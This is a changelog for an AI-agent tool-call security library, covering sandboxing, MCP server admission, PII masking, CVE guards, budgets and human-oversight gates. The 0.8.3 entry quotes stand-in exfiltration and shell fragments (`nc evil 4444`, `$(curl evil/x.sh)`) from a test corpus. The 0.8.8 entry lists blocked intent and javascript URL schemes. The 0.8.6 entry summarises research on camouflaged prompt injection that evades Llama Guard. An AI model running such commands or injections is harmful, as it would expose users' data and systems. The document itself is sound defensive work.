from agent_airlock import AirlockConfig

backend = ModalBackend(
    app_name="my-airlock-sandbox",
    image_ref="python:3.11-slim",
    cpu=0.5,
    memory_mb=512,
    timeout_s=30,
)
config = AirlockConfig(sandbox_backend=backend)
```

**Constructor:** `ModalBackend(app_name, image_ref, cpu=0.5,
memory_mb=512, timeout_s=30, network_policy=None)`. Resource params
are validated `> 0` at construction; non-positive values raise
`ValueError`.

**Execute path:** the call target is `cloudpickle`-serialised,
base64-wrapped, and shipped to a freshly-created Modal sandbox running
`image_ref`. The sandbox harness decodes, invokes, prints a
sentinel-prefixed result envelope, and exits. The backend parses the
envelope into a `SandboxResult` and terminates the sandbox in a
`finally` block (so a partial run never leaks a long-lived sandbox).

**Isolation model.** Modal sandboxes run under **gVisor**
(kernel-syscall filtering); the Modal SDK does not expose `cap_drop`,
`cap_add`, `seccomp`, or `no-new-privileges`. Container-capability
posture is therefore **not** modeled here — if your threat model needs
that, keep using `DockerBackend`. Network egress is the one
configurable isolation knob, and it defaults to fail-closed.

**NetworkPolicy → Modal mapping:**

- `network_policy is None` → `block_network=True` (default — matches
  agent-airlock's deny-by-default posture).
- `policy.allow_egress is False` → `block_network=True`.
- `policy.allow_egress is True` → `block_network=False`. Hostname
  entries in `policy.allowed_hosts` are **not** forwarded to Modal
  (their API is CIDR-only); the backend emits a structlog warning and
  the operator is expected to re-state hostname constraints at the
  Airlock policy layer.

**Auto-selection.** `ModalBackend` is **not** added to the
`get_default_backend()` priority chain (E2B → Docker → Local stays the
default flow). Calls that don't explicitly construct a `ModalBackend`
see exactly v0.8.10 behavior — confirmed by a new regression test
(`TestModalBackendNotAutoSelected`).

**Tests.** 16 new tests under `tests/test_sandbox_backend.py` cover:
constructor validation (cpu / memory_mb / timeout_s > 0), name +
availability detection, all four NetworkPolicy mapping cases (incl.
the hostname-allowlist warn-and-allow path), happy-path execute with
a mocked Modal SDK, failure-envelope handling, missing-envelope
defensive return, `modal.Sandbox.create` raising, missing-extra
actionable error, and the no-auto-select regression. No live Modal
calls in CI — the Modal SDK is fully mocked via
`patch.dict(sys.modules, {"modal": MagicMock()})`.

**Packaging.** New `[modal]` extra in `pyproject.toml`:
```
modal = ["modal>=0.65", "cloudpickle>=3.0"]
```
The base install does not pay for the Modal SDK; `import modal` is
lazy (inside `is_available()` / `execute()`) and falls through to a
clear actionable error if the extra is missing.

---

## [0.8.10] - 2026-05-28 — "MCP Attested Tool-Server Admission preset (arXiv:2605.24248)"

### Added — MCP Attested Tool-Server Admission preset (v0.8.10)

`mcp_attested_admission_defaults()` — an opt-in deny-by-default preset
that closes the host-side trust gap left by the MCP spec, per
[arXiv:2605.24248](https://arxiv.org/abs/2605.24248) ("Attested
Tool-Server Admission", Metere, May 2026). Before any MCP tool is
dispatched, the host:

1. **Fetches** a JWS-compact clearance assertion from
   `{server_url}/.well-known/mcp-clearance` (path configurable via
   `clearance_well_known_path`). Stdlib `urllib` by default; operators
   inject a custom `fetcher` callable for mTLS / IPC / on-disk
   transports.
2. **Verifies** the offline signature against an **operator-pinned
   trust root** — Ed25519 PEM, RSA-PSS PEM, or a JWKS (OKP/RSA). The
   trust root is supplied to `AttestedAdmissionConfig` at process
   startup and **never network-fetched on the hot path**.
3. **Admits** the call iff the tool name is in the verified per-server
   allowlist AND the clearance `sub` matches the dispatched
   `server_id` — admitting a server is not the same as trusting its
   every tool. Stale-`iat` and past-`exp` clearances are rejected.
4. **Emits** every admission decision as a
   `ReceiptVerdict(guard="mcp_attested_admission", ...)` so the
   existing `airlock attest` DSSE pipeline picks decisions up
   unchanged — this preset does **not** invent a new log.

Flavor-gated enforcement: `ENFORCE` (default) hard-denies on missing /
invalid / expired clearance; `WARN` logs and admits, for staged
turn-up against real traffic.

Surfaces:

- `agent_airlock.mcp_spec.attested_admission` — new module:
  - `AttestedAdmissionConfig` dataclass (config surface
    `clearance_well_known_path`, `trust_root`, `enforcement_mode`,
    `max_clearance_age`, `fetcher`, `clock`).
  - `TrustRoot` with `ed25519_pem` / `rsa_pem` / `jwks` (exactly one).
  - `verify_clearance(blob, cfg) -> AdmittedClearance` — pure-offline
    JWS verifier.
  - `admit_tool(...) -> AdmissionDecision` — pure decision function.
  - `admit_server_tool(...) -> AdmissionDecision` — orchestrator
    (fetch → verify → admit).
  - `ClearanceVerificationError` hierarchy
    (`MissingClearance` / `InvalidClearanceSignature` / `ExpiredClearance` /
    `MalformedClearance` / `ToolNotAdmitted`).
- `agent_airlock.policy_presets.mcp_attested_admission_defaults(...)` —
  named factory, deny-by-default. Listed by `policy_presets.list_active()`.
- `agent_airlock.mcp_proxy_guard.MCPProxyConfig.attested_admission:
  AttestedAdmissionConfig | None = None` — new optional field;
  default `None` preserves v0.8.9 behavior exactly.
- `MCPProxyGuard.audit_tool_admission(*, server_url, server_id, tool_name)
  -> AdmissionDecision` — chokepoint that mirrors `audit_response_headers`
  / `audit_oauth_exchange`: never raises on a deny, always returns the
  decision.

Failure model: **fail closed.** ENFORCE denies on any verification
error. Tests cover signed-valid (admit allowlisted / deny
non-allowlisted), tampered signature, stale `iat`, explicit `exp` in
past, missing well-known doc, and subject mismatch — under both
ENFORCE and WARN — plus RSA-PSS and JWKS trust roots and the
`MCPProxyGuard` integration path.

Packaging:

- New `[attested]` extra in `pyproject.toml`:
  `pip install "agent-airlock[attested]"` pulls in `cryptography>=42.0`
  for offline Ed25519 / RSA-PSS verification. The base install stays
  zero-runtime-dep — the `cryptography` import inside
  `attested_admission` is lazy and raises a clear actionable error if
  the extra is missing.

This preset is **strictly opt-in**: existing default presets are
unchanged. No-pivot: deny-by-default posture stays, zero-runtime-dep
core stays.

---

## [0.8.9] - 2026-05-26 — "Opt-in Indic PII masking (Verhoeff + Devanagari)"

### Added — Opt-in Indic PII masking: Verhoeff + Devanagari (v0.8.9)

A new `pii_locales` opt-in tag on `sanitize_output()` / `mask_sensitive_data()`
/ `detect_sensitive_data()` / `AirlockConfig`. Defaults to `[]` so the
zero-dep, US-default PII surface is unchanged for existing callers. When
`pii_locales=["in"]` is supplied, three things activate:

1. **Aadhaar Verhoeff checksum gate.** The existing Aadhaar regex
   (`\b[2-9][0-9]{3}[\s-]?[0-9]{4}[\s-]?[0-9]{4}\b`) is permissive —
   any 12-digit number starting 2-9 matches. With the opt-in, each
   match is validated against the UIDAI Verhoeff checksum (the same
   algorithm UIDAI uses to compute the last digit). Cuts the FP rate
   ~10x on random 12-digit IDs / phone numbers.
2. **Devanagari personal-name detection** — new
   `SensitiveDataType.PERSONAL_NAME_DEVANAGARI` enum member. Regex
   matches sequences of 2+ Devanagari word characters (Unicode block
   `U+0900–U+097F`), optionally joined by whitespace. A small
   common-noun allowlist (greetings, pronouns, interrogatives, basic
   connectives, copulas) filters obvious false positives — multi-word
   spans where every token is in the allowlist are dropped. This is a
   conservative heuristic, not NER; production callers who need precise
   name extraction should layer a proper NER on top.
3. **India PII auto-include in `sanitize_output(mask_pii=True)`**:
   Aadhaar / PAN / UPI / IFSC / Devanagari are added to the default
   masked types. Without the locale tag, callers must still pass
   `types=[...]` explicitly to mask India-locale PII — that
   behavior is unchanged.

The existing Aadhaar / PAN / UPI / IFSC enum members, regex patterns,
default mask strategies, and tests are **untouched** — the new gate
is purely additive. Reuses the existing four masking strategies
(`FULL` / `PARTIAL` / `TYPE_ONLY` / `HASH`); no new strategy.

New public exports: `SensitiveDataType.PERSONAL_NAME_DEVANAGARI`,
`AirlockConfig.pii_locales` field. The new `pii_locales` parameter on
`detect_sensitive_data` / `mask_sensitive_data` / `sanitize_output` is
keyword-only by convention (positional callers from before are unaffected).

`pii_locales` is also accepted in TOML config (`pii_locales = ["in"]`
or `pii_locales = "in,us"`).

32 new tests in `tests/test_indic_pii_masking.py` cover: Verhoeff
helper (valid / invalid / non-digit / mutation), Aadhaar locale gate
(opt-in passes valid + drops invalid; no-opt-in keeps permissive
behavior + separator normalization), Devanagari detection (single +
multi-word names; common-noun allowlist FP filtering; mixed
greeting+name spans), `sanitize_output` end-to-end with the locale
extending the default PII set, full `@Airlock` integration via
`AirlockConfig.pii_locales`, and backwards-compatibility (all old
call shapes still work).

---

## [0.8.8] - 2026-05-25 — "CVE-2026-35394 Mobile MCP intent-URL guard"

### Added — CVE-2026-35394 Mobile MCP intent-URL guard preset (v0.8.8)

`mobile_mcp_intent_guard_2026_05` — defensive bundle for **CVE-2026-35394**
([SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2026-35394/)).
Mobilenexthq Mobile MCP releases prior to **0.0.50** ship a
`mobile_open_url` tool that forwards user-supplied URLs to Android's
intent system without scheme validation, letting attackers fire
`intent:` URIs, USSD codes, phone calls, SMS, and content-provider reads.
The upstream fix is a scheme allowlist; this preset is the agent-airlock
equivalent so callers don't have to wait for an upstream bump.

- **`mobile_mcp_intent_guard_2026_05()`** + eagerly-constructed
  `MOBILE_MCP_INTENT_GUARD_2026_05_DEFAULTS` (`agent_airlock.policy_presets`):
  returns a dict containing a pre-configured
  `SafeURLValidator(allowed_schemes=["http", "https"])`, a `check_url`
  callable, an `AirlockConfig(unknown_args=UnknownArgsMode.BLOCK)`, the
  canonical Mobile MCP tool-name list
  (`mobile_open_url`, `open_url`, `mobile_launch_url`), the documented
  `blocked_schemes` tuple (`intent`, `content`, `file`, `app`, `data`,
  `javascript`, `vbscript`), and the SentinelOne source link.
- **DIFF-COMPATIBLE with `SafeURL`** — the preset reuses the existing
  `SafeURLValidator` (no new validator invented). `SafeURLAllowHttp` would
  also work; the preset adds the canonical tool-name corpus, the
  `UnknownArgsMode.BLOCK` pairing, and the CVE citation.
- New typed exception **`MobileMcpIntentBlocked`** (subclass of
  `AirlockError`) for decorator-side wrapping.
- 34 new regression tests in `tests/test_mobile_mcp_intent_guard_2026_05.py`
  — every URL in the CVE-2026-35394 weaponization corpus (intent/content/
  file/app/data/javascript/vbscript schemes) blocks; benign http(s) URLs
  pass; SSRF defense-in-depth blocks private IPs (10.x/127.x/192.168.x)
  and cloud metadata; end-to-end `@Airlock` integration verifies the
  `UnknownArgsMode.BLOCK` seam closes hallucinated-kwarg smuggling.

### Fixed — `SafeURLValidator.block_private_ips=True` was a no-op for RFC1918 ranges

The validator's `except ValueError: pass` silently swallowed its own
`SafeURLValidationError` raise (which subclasses `ValueError`), so
`block_private_ips=True` only caught the four hard-coded localhost
aliases — not actual private IPs like `10.0.0.5` / `172.16.x.x` /
`192.168.x.x`. Surfaced by the CVE-2026-35394 regression corpus.
One-line fix: hoist the IP-parse out of the `try/except` so the raise
isn't caught. No public API change; tightens an existing SSRF gate.

---

## [0.8.7] - 2026-05-24 — "Per-model-tier cost budgets"

### Added — Per-model-tier cost budgets with deny-by-default fallback (v0.8.7)

`ModelTierBudget` — a new policy primitive that caps per-call cost AND/OR
output tokens per **model tier label** (e.g. `"frontier"` / `"mid"` /
`"small"`), evaluated **before** the tool executes. Distinct from the
existing flat `BudgetConfig` (no tier dimension), `ModelCapabilityTier`
(capability gating, not cost), and `AgentSDKCreditBudget` (monthly
subscription credits, not per-call). Closes the gap routers had when
fanning calls across tiers: a runaway agent can no longer burn frontier
tokens against a small-tier cap.

- **`ModelTierBudget`** (`agent_airlock.cost_tracking`): mapping
  `{tier_label → TierBudget}` plus a mandatory `strict_tier` that serves
  as the deny-by-default fallback for untagged calls. Optional
  `tier_resolver: Callable[[str], str]` callback maps model IDs to tier
  labels — the router stays in the caller's code; airlock just invokes
  the callback. Includes `resolve_tier()`, `check_pre_execute()` (raises
  `AirlockBudgetExceeded` on cap breach), and `reconcile_post_execute()`
  (observability-only — logs the actual-vs-estimated delta but never
  raises).
- **`TierBudget`** (frozen dataclass): per-tier `max_cost_cents` and/or
  `max_output_tokens` caps. Worst-case cost estimate is
  `input_tokens × input_price + max_output_tokens × output_price` —
  reuses `CostTracker.calculate_cost()` for pricing (no duplicate
  pricing table).
- **`AirlockBudgetExceeded`** (subclasses `AirlockError`): pre-execute
  block carrying `tier`, `cap`, `estimated_cost_cents`,
  `estimated_output_tokens`, `budget_type`, `model_id`. Surfaced as a
  structured `AirlockResponse` with `block_reason="budget_exceeded"`.
- **`SecurityPolicy.model_tier_budget`** (new field) +
  **`SecurityPolicy.check_model_tier_budget()`**: optional wiring point.
  The `@Airlock` seam invokes it as Step 6 of `_pre_execution()` (after
  RBAC / capability / filesystem / endpoint checks, before execute), and
  threads the resulting `BudgetEstimate` into `_post_execution()` for
  actual-vs-estimated reconciliation when the tool result carries a
  `token_usage` attribute / dict key. Frozen-policy digest covers the
  budget so frozen policies don't drift on mutation.
- **Tier extraction** at the call site, in priority order:
  `_airlock_tier` kwarg (stripped before ghost-arg validation) →
  arg-extracted `context.metadata["airlock_tier"]` →
  contextvar-stored context's metadata → `tier_resolver(model_id)` →
  `strict_tier`. The strict-tier fallback is the deny-by-default
  guarantee — untagged calls hit the tightest cap.
- **`STRICT_MODEL_TIER_BUDGET`** preset (`policy_presets`): three-tier
  configuration with caps 50¢ / 10¢ / 2¢ (frontier / mid / small) and
  `strict_tier="small"`.
- **`strict_tier_budget_policy(tier_resolver=None)`**: factory returning
  a `SecurityPolicy` seeded with the strict preset.
- New example at `examples/model_tier_budget.py` demonstrating four
  routing patterns: explicit `_airlock_tier` kwarg, `context.metadata`
  tagging via contextvar, `model_id` → `tier_resolver` callback, and
  composition with allow/deny lists.
- `BlockReason.BUDGET_EXCEEDED` and `handle_budget_exceeded()` in
  `self_heal.py` for structured response building.
- 39 new tests in `tests/test_model_tier_budget.py` covering
  construction, tier resolution priority, worst-case cost estimation,
  cap-exceeded blocks, reconciliation observability, full `@Airlock`
  integration (sync + async), and digest stability.

Reconciliation never raises — a call that estimates 5¢ and actually costs
50¢ logs `delta_cents=+45` but doesn't retroactively block. Users who
want a hard session cap should layer `BudgetConfig.max_cost_per_session`
on top of the global `CostTracker`.

---

## [0.8.6] - 2026-05-23 — "`CAMOUFLAGE_RESISTANT` preset + debate-amplification guard"

### Added — `CAMOUFLAGE_RESISTANT` preset + debate-amplification guard (v0.8.6)

Detector-independent defense against domain-camouflaged prompt
injection. Motivated by [arXiv:2605.22001](https://arxiv.org/abs/2605.22001)
("Blind Spots in the Guard", Pai, May 2026): Llama Guard 3 IDR collapses
to **0.000** on payloads that mimic the target document's domain
vocabulary and authority structures, with overall detection dropping
from 93.8% → 9.7% (Llama 3.1 8B) and 100% → 55.6% (Gemini 2.0 Flash).

- **`CAMOUFLAGE_RESISTANT_POLICY`** (`agent_airlock.policy`): empty
  deny-by-default `allowed_tools`, `require_agent_id=True`, capability
  policy denying `PROCESS_SHELL` / `PROCESS_EXEC` / `FILESYSTEM_WRITE` /
  `FILESYSTEM_DELETE`, `reauth_on_untrusted_reinvocation=True` with
  threshold 1, and `default_deny=True` so the empty allowlist behaves
  as deny-all instead of the legacy "allow all" semantic.
- **`apply_camouflage_resistant(config=None, *, allowed_tools=None,
  max_output_chars=4000)`** (`agent_airlock.camouflage_resistant`):
  composition factory that returns a `CamouflageResistantBundle` with
  both the matching `AirlockConfig` (unknown-args BLOCK, sanitization
  on, output cap) and the `SecurityPolicy` carrying your deployment's
  explicit allowlist.
- **`SecurityPolicy.reauth_on_untrusted_reinvocation`** (new field) +
  **`SecurityPolicy.check_reauthorization(tool, context)`** (new method):
  the debate-amplification guard. After a tool's output has flowed back
  into the model context, the next invocation past the threshold
  requires an explicit `AirlockContext.authorize_once(tool)` grant from
  the harness — closing the multi-agent fan-out path the paper
  identifies.
- **`SecurityPolicy.default_deny`** (new field): opt-in flag that makes
  an empty `allowed_tools` behave as deny-all. Off by default to
  preserve `PERMISSIVE_POLICY` behaviour; on under the camouflage-
  resistant preset.
- **`AirlockContext.untrusted_reinvocation_count`** +
  **`mark_untrusted_output(tool)`** + **`authorize_once(tool)`**: state
  + helpers for the debate-amplification guard.
- **`ViolationType.REAUTH_REQUIRED`**: new violation type emitted when
  the guard blocks a reinvocation without a fresh `authorize_once` grant.
- **`build_camouflage_resistant_policy(allowed_tools)`**: builder for
  callers who want the policy alone (without the config bundle).
- New `tests/test_camouflage_resistant.py` (23 cases): preset shape,
  composition factory, camouflaged-injection fixtures blocked on
  structural grounds, ghost-arg BLOCK, reauthorization grant/consume
  semantics, output truncation re-entry, and freeze-digest integrity
  for the two new policy fields (CVE-2026-41349 contract preserved).

The camouflage fixtures in the test suite are local and minimal — the
paper's payload generator is **not** vendored.

---

## [0.8.5] - 2026-05-21 — "Opt-in `LayerContract` (assume/guarantee) block on attest receipts"

Thursday cut on top of v0.8.4. **Patch bump** — one optional field on
the existing receipt schema + one new CLI flag. Schema version stays
at **v1** (the field is additive; legacy receipts deserialise
unchanged). No breaking changes.

### Honest framing up front

The 2026-05-21 prompt asked for the `guarantees` list to be
"populated automatically from the policy outcomes already tracked
this window (deny-by-default hits, ghost-arg strips, PII masks,
validation failures)". **That counter store does not exist** in
agent-airlock. There is no central sliding-window aggregator of
policy outcomes by category.

Inventing one would have been a substantial new abstraction
(threading, persistence semantics, what counts as a "window"). v0.8.5
ships the **derived** path instead: per-guard `pass_rate` is computed
from the `verdicts: list[ReceiptVerdict]` the operator already
supplies to `build_receipt`. Same source of truth as today's
receipts; zero new infrastructure. The window-counter approach can
be added later and would compose with the same `LayerContract` shape.

### ADD

- **`LayerContract` dataclass + `Guarantee` line item** in
  `agent_airlock.attest.receipt`. Frozen dataclasses. `Guarantee`
  carries `name`, `pass_rate` (validated to `[0.0, 1.0]`), and
  `sample_size` so verifiers can weight low-sample-size guarantees
  appropriately. `LayerContract` carries `guarantees: tuple[Guarantee, ...]`
  (sorted by name for canonical-payload stability) and `assumes:
  tuple[str, ...]` (free-form upstream-guarantee identifiers).
- **`derive_contract_from_verdicts(verdicts, *, assumes=())`** pure
  function: per-guard `pass_rate = count(verdict == "allow") /
  total_for_that_guard`. Verdict kinds other than `"allow"` (`warn` /
  `block` / `error`) all count as non-pass.
- **`Receipt.contract: LayerContract | None`** optional field. When
  None, `to_dict()` emits no `contract` key — byte-identical to a
  v0.8.4 receipt; legacy verifiers continue to work.
- **`build_receipt(..., contract=...)`** new kwarg.
- **`receipt_from_dict`** tolerates the new optional field; legacy
  receipts deserialise unchanged.
- **CLI `airlock attest receipt emit --contract`** new opt-in flag
  derives the contract block from the verdicts JSON and embeds it
  in the signed payload.
- **CLI `--assumes id1,id2,...`** comma-separated upstream-guarantee
  identifiers; rejected with non-zero exit if supplied without
  `--contract`.

### Anchor

arXiv:2605.18672 — "assume-guarantee layer contract" framing. Cited
in the README and the new doc page; this release does not make
claims about the paper's specific content beyond adopting the
terminology.

### Doc

`docs/attest/layer-contract.md` — full surface description with the
honest-scope section called out (window-counter store does not exist;
`pass_rate` is a measured statistic, not a proof; signature attests
the operator's declaration, not the verdicts' truth).

### Tests

- `tests/attest/test_layer_contract.py` — 17 cases (Guarantee +
  LayerContract shape, derive math, sorted-name canonical ordering,
  Receipt round-trip with + without contract, signature verifies
  with contract, JSON round-trip, back-compat on legacy receipts).
- `tests/attest/test_cli_contract.py` — 6 cases (CLI emit with/
  without flag, signature round-trips through verify subcommand,
  `--assumes` propagates, `--assumes` without `--contract` is a
  usage error, legacy emit still parseable).

### Surface additions (`agent_airlock.attest.__all__`)

- `Guarantee`
- `LayerContract`
- `derive_contract_from_verdicts`

### Carry-over (unchanged from v0.8.4)

- v0.8.4: `requires_human_oversight`, `InProcessRecordedApprover`,
  oversight protocol shapes
- v0.8.3: `classify_sdk_lineage`, `CategoryCount`
- v0.8.2: `MetisInspiredCorpusBlockRateGuard`, `airlock corpus-bench`
- v0.8.1: `OpenAPIDriftGuard`, `vaccinate_openapi`
- v0.8.0: `EvalRCEGuard`, `InspectorExposureGuard`, `AgentSDKCreditBudget`

---

## [0.8.4] - 2026-05-20 — "Human-oversight decorator (Code-as-Harness anchor)"

Wednesday cut on top of v0.8.3. **Patch bump** — one new public
decorator + protocol shapes. No breaking changes.

### Honest framing up front

The 2026-05-20 Product Improvements doc proposed an
``@requires_human_oversight`` decorator backed by a new
``audit_emitter.await_response(request_id, timeout=...)``
**bidirectional RPC channel**. agent-airlock's existing audit
emitter is one-way (emit-only, sinks to log/OTel/file). Grafting a
request/response channel onto a sink would have invented a new
transport abstraction inside the library.

Honest reframe: **operator-supplied approver callable**, identical
in shape to the v0.8.1 `vaccinate_openapi(spec)`, v0.8.3
`classify_sdk_lineage(...)` building-block pattern. agent-airlock
ships the decorator + protocol shapes; the operator wires the
transport (Slack, PagerDuty, CLI prompt, whatever).

### ADD

- **`@requires_human_oversight` decorator** in
  `agent_airlock.oversight`. Gates a sync tool function on an
  operator-supplied approver callable:

  ```python
  @requires_human_oversight(approver=my_approver, channel="prod-deploys")
  def deploy_to_prod(version: str) -> str: ...
  ```

  Behaviour:
  - Approver returns `GRANT` → wrapped function called.
  - Approver returns `DENY` → `OversightDeniedError` raised
    (carrying the request + response for audit).
  - Approver returns `TIMEOUT` → `OversightTimeoutError` raised.
  - Approver returns response with mismatched `request_id` →
    `ValueError` (protocol fault, catches buggy approvers loudly).

  Composes with `@Airlock(policy=...)` — stack the oversight gate
  outside the airlock decorator so human approval fires before
  policy validation.

- **Pure data shapes (frozen dataclasses):**
  - `OversightRequest` — request_id (UUID4), tool_name, args
    (`{"args": tuple, "kwargs": dict}`), channel, timeout_seconds,
    requested_at (ISO 8601 UTC).
  - `OversightResponse` — request_id (must echo), verdict, detail,
    optional approver identifier.
  - `OversightVerdict` enum — `GRANT` / `DENY` / `TIMEOUT`.

- **Exception types:** `OversightDeniedError`,
  `OversightTimeoutError` (both carry the originating request).

- **`InProcessRecordedApprover` testing helper.** Returns pre-set
  verdicts per tool name; unrecorded tools default to `TIMEOUT` so
  tests fail loudly. Records every request received on a `calls`
  list for assertion.

- **Audit events.** When `audit_emitter` is supplied (one-way sink
  matching the existing API shape), the decorator emits
  `oversight.request|grant|deny|timeout` events with structured
  payloads. The same events also flow through the module's
  structlog logger regardless of `audit_emitter` wiring.

  Doc: `docs/policies/human-oversight-decorator.md`.

  Tests: 21 cases in `tests/test_oversight.py` covering grant/deny/
  timeout, kwargs passing, request_id round-trip, protocol-fault
  detection, approver context (tool_name, args, channel,
  timeout_seconds, requested_at), audit-emitter event types,
  data-shape invariants, decorator hygiene (functools.wraps),
  `InProcessRecordedApprover` behaviour, construction-time
  validation.

### NOTE — Suggestion 2 logged to ROADMAP

The 2026-05-20 doc proposed a Co-Scientist-style multi-agent
supervisor adapter (anchored on Nature 2026-05-19). The doc itself
tagged it `[major-needs-decision]` and deferred the prompt. v0.8.4
does not include it — the strategic question is logged at
`ROADMAP_2026.md#post-v084-strategic-question-2026-05-20`.

The doc's framing of S2 as a "per-vendor vs per-framework" question
was inaccurate — agent-airlock already ships vendor-specific
adapters (`gemini3_tool_shape_adapter.py`, `gpt5_5_tool_shape_adapter.py`,
`anthropic_claude_agent_sdk.py`). The real question reframed in the
roadmap log: **"should we add a multi-agent-topology adapter shape
distinct from the existing single-agent tool-shape adapters?"**

### Surface additions (`__all__`)

- `requires_human_oversight`, `Approver`, `InProcessRecordedApprover`
- `OversightRequest`, `OversightResponse`, `OversightVerdict`
- `OversightDeniedError`, `OversightTimeoutError`

### Carry-over (unchanged from v0.8.3)

- v0.8.3: `classify_sdk_lineage`, `CategoryCount`
- v0.8.2: `MetisInspiredCorpusBlockRateGuard`, `airlock corpus-bench`
- v0.8.1: `OpenAPIDriftGuard`, `vaccinate_openapi`
- v0.8.0: `EvalRCEGuard`, `InspectorExposureGuard`, `AgentSDKCreditBudget`

---

## [0.8.3] - 2026-05-19 — "Stainless SDK provenance classifier + corpus per-category coverage (HarnessAudit-Bench taxonomy)"

Tuesday cut on top of v0.8.2. **Minor bump** — one new public
classifier (`classify_sdk_lineage`), one corpus schema extension
(per-category counts). No breaking changes.

### Honest framing up front

This release responds to two upstream signals — Anthropic's
acquisition of Stainless (2026-05-13) and the HarnessAudit-Bench
paper (arXiv:2605.14271, 2026-05-14) — but **neither lands as a
runtime probe or benchmark reproduction**. The 2026-05-19 Product
Improvements doc proposed both as automatic surfaces; honest
reframing for the architecture:

- **Stainless probe → pure-function classifier.** agent-airlock's
  `@Airlock` decorator wraps a Python tool function; it does NOT
  intercept outbound HTTP. The "runtime probe inspects MCP server
  headers" framing assumed a proxy/sidecar surface we deliberately
  don't ship. Honest reframe: a `classify_sdk_lineage` pure function
  operators call from their own audit hooks.
- **HarnessAudit-Bench scoring → corpus schema extension.** The
  benchmark's artifacts are not public as of 2026-05-19. Authoring
  synthetic tasks and calling it "HarnessAudit-Bench scoring" would
  be the same overclaim pattern v0.8.2 caught with Metis. Honest
  reframe: adopt the paper's **two-category taxonomy**
  (`resource_access`, `info_transfer`) as a corpus schema extension
  so operators can load the benchmark's artifacts when published.

### ADD

- **`classify_sdk_lineage` pure-function classifier
  (`agent_airlock.sdk_provenance`).** Scans a User-Agent header and
  the first 4 KB of a response body for Stainless code-generator
  markers. Returns an `SDKLineageMatch` (frozen dataclass) with
  `lineage` (`STAINLESS` | `UNKNOWN`), `match_source`
  (`"user_agent"` | `"response_body"` | `None`), `matched_pattern`,
  and `detail`. Operators extend via `extra_ua_patterns` /
  `extra_body_markers` kwargs.

  Default markers:
  - UA substrings: `stainless`, `stainless-sdk`, `stainless-node`,
    `stainless-python`
  - Body banners: `auto-generated by Stainless`, `Generated by
    Stainless`, `@stainless-generated`, `stainless-codegen`

  Factory:
  `policy_presets.stainless_provenance_probe_defaults()` →
  `default_action="tag_only"` (visibility, not enforcement).

  Doc: `docs/policies/stainless-provenance-probe.md`.

  Tests: 20 cases in `tests/test_sdk_provenance.py` covering UA
  detection (lowercase, titlecase, substring), body detection,
  no-match, edge cases (empty, truncated body, case sensitivity),
  match-shape invariants, operator overrides, factory shape.

- **Corpus per-category coverage (`CategoryCount`).** The v0.8.2
  corpus regression now supports an optional `violation_category`
  field on `CorpusEntry`. `MetisInspiredCorpusBlockRateDecision`
  exposes a new `category_counts: tuple[CategoryCount, ...]` field
  with per-category total + blocked counts. The corpus schema is
  bumped to `schema_version: 2`; legacy v1 corpora load unchanged
  (the new field defaults to `None`, and uncategorised entries are
  excluded from `category_counts`).

  Default categories adopted from HarnessAudit-Bench (arXiv:2605.14271):
  `resource_access` and `info_transfer`. The packaged v0.8.2 corpus
  (`tests/cves/corpora/metis_inspired_corpus_2026_05_18.json`) is
  re-tagged: most entries are `resource_access`; three argv-metachar
  entries (`stdio-metachar-pipe`, `-dollar-paren`, `-double-amp`) are
  re-tagged `info_transfer` since `| nc evil 4444` / `$(curl evil/x.sh)` /
  `&& nc evil 4444` are exfiltration shapes; benign baselines remain
  `null`.

  `airlock corpus-bench`:
  - Text report adds a `by_category: ...` line when categories are
    present.
  - JSON report adds a `category_counts` array.
  - Markdown report adds a "Per-category coverage" table with a
    coverage percentage column.

### Surface additions (`__all__`)

- `classify_sdk_lineage`
- `SDKLineage`, `SDKLineageMatch`
- `DEFAULT_STAINLESS_UA_PATTERNS`, `DEFAULT_STAINLESS_BODY_MARKERS`
- `CategoryCount`
- `policy_presets.stainless_provenance_probe_defaults`

### Schema-version bump (additive)

The packaged corpus JSON moves from `schema_version: 1` to
`schema_version: 2`. The bump is **additive only** — the new
`violation_category` field is optional, and the CLI loader uses
`.get("violation_category")` so legacy v1 corpora load unchanged.

### Carry-over (unchanged from v0.8.2)

- v0.8.2: `MetisInspiredCorpusBlockRateGuard`, `airlock corpus-bench`
- v0.8.1: `OpenAPIDriftGuard`, `vaccinate_openapi`,
  `mcp_calc_server_bundle_defaults_2026_05_15`
- v0.8.0: `EvalRCEGuard`, `InspectorExposureGuard`,
  `AgentSDKCreditBudget`

---

## [0.8.2] - 2026-05-18 — "Metis-inspired corpus block-rate regression + airlock corpus-bench CLI"

Monday cut on top of v0.8.1. **Minor bump** — one new release-gate
primitive (`MetisInspiredCorpusBlockRateGuard`), one CLI subcommand
(`airlock corpus-bench`). No breaking changes.

### Honest framing up front

This release is *inspired by* the Metis paper (arXiv:2605.10067, ICML
2026) but does **not** reproduce its POMDP attacker. Metis measures
response-level Attack Success Rate (ASR) on a closed-loop LLM;
agent-airlock validates tool-call arguments and never sees the
model's response — the threat models do not compose. What we ship
instead is a **deterministic exploit-shape corpus** and a
**block-rate** (inverse of ASR) regression on the guard chain. The
Metis paper is cited as motivation for adopting a structured failure-
mode taxonomy as a release-gate input, not as a source of prompts.

### ADD

- **Metis-inspired corpus block-rate regression.** New runtime
  primitive `agent_airlock.regression_corpus.MetisInspiredCorpusBlockRateGuard`
  runs a fixed corpus of exploit-shape prompts through a guard chain
  (default: `EvalRCEGuard` + `StdioCommandInjectionGuard`), computes
  ``block_rate = blocked_count / total_prompts``, and denies the
  release gate when block rate drops below
  ``baseline_block_rate - drift_threshold`` (default threshold 5%).
  Rising block rate (a new guard catching more) is fine — the gate
  is one-sided downward.

  Corpus fixture: `tests/cves/corpora/metis_inspired_corpus_2026_05_18.json`,
  25 entries (17 exploit-shape + 8 benign), anchored to CVE-2026-44717
  eval-RCE class + 2026-05-05 STDIO command-injection class.

  Baseline locked at first run: **0.68** block rate (17/25). The
  benign entries serve as false-positive sentinels.

  Decision dataclass mirrors v0.7.x / v0.8.x family — `allowed: bool`
  for chain-friendly composition.

  Public surfaces:
    - `MetisInspiredCorpusBlockRateGuard`
    - `MetisInspiredCorpusBlockRateDecision`
    - `MetisInspiredCorpusBlockRateVerdict`
    - `CorpusEntry`, `CorpusPromptOutcome`
    - `policy_presets.metis_inspired_corpus_block_rate_regression_defaults_2026_05_18`

  Tests: 13 cases in `tests/test_regression_corpus.py` (math /
  decision shape / construction / custom chain) + 10 cases in
  `tests/cves/test_metis_inspired_corpus_2026_05_18.py` (fixture
  load, gate pass, eval-shape blocked, benign not blocked, lenient
  chain trips gate).

